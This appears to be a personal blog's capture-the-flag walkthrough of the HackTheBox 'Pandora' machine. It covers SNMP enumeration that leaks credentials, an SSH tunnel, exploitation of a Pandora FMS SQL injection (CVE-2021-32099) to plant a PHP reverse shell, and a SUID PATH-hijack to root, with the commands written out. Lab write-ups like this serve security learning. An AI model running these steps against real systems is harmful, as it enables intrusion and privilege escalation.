---
title: "Hackthebox Pandora Walkthrough"
description: "Hackthebox Pandora Walkthrough"
date: 2026-11-09 22:41:12 +0530
categories: [Walkthrough]
tags: [hackthebox,Pandora,Walkthrough,Linux]
image :
    path : /assets/img/pandora/banner.png
---

- Pandora is a Linux Easy Level Machine . SNMP leaks a process running with daniel's credentials in its command line , i SSH in as daniel , tunnel to an internal Pandora FMS console and abuse an unauthenticated SQL injection to get a shell as matt , then exploit a SUID `pandora_backup` binary with a PATH hijack to reach root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH and an Apache site , and a UDP scan reveals SNMP on 161 .

```
$ nmap -sC -sV -p- 10.129.7.225 ...
22/tcp open  ssh   OpenSSH 8.2p1 Ubuntu
80/tcp open  http  Apache 2.4.41

$ nmap -sU 10.129.7.225
161/udp open snmp
```

- SNMP answers to the `public` community string , and walking the process table leaks a command run with daniel's credentials on the argument line .

```
$ snmpwalk -c public -v2c 10.129.7.225
iso...25.4.2.1.5.1145 = STRING: "-u daniel -p HotelBabylon23"
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- those creds work over SSH as daniel , but user.txt belongs to matt . a Pandora FMS console runs on localhost ( vhost `pandora.pandora.htb` ) so i forward it over SSH .

```
$ ssh -L 5000:localhost:80 daniel@10.129.7.225
```

- Pandora FMS v7.0NG.742 is vulnerable to an unauthenticated SQL injection in `chart_generator.php` ( CVE-2021-32099 ) that lets me forge an admin session . from there i upload a PHP shell and land as matt , who owns user.txt .

```
$ python3 sqlpwn.py -t localhost:5000 -f reverse.php
[+] Pwned :)
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- matt can run a SUID `pandora_backup` binary owned by root , which calls `tar` without an absolute path .

```
matt@pandora:~$ ls -lah /usr/bin/pandora_backup
-rwsr-x--- 1 root matt 17K /usr/bin/pandora_backup
```

- so i drop a malicious `tar` in `/tmp` , prepend `/tmp` to PATH and run the backup binary — it executes my `tar` as root and drops me into a root shell .

```
matt@pandora:/tmp$ echo -e '#!/bin/bash\n/bin/bash' > /tmp/tar
matt@pandora:/tmp$ chmod +x /tmp/tar
matt@pandora:/tmp$ export PATH=/tmp:$PATH
matt@pandora:/tmp$ /usr/bin/pandora_backup
root@pandora:/tmp# cat /root/root.txt
```

- Pandora done . an SNMP leak of daniel's creds for the foothold , a Pandora FMS unauthenticated SQLi to pivot to matt , and a SUID backup binary abused with a PATH hijack on `tar` for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
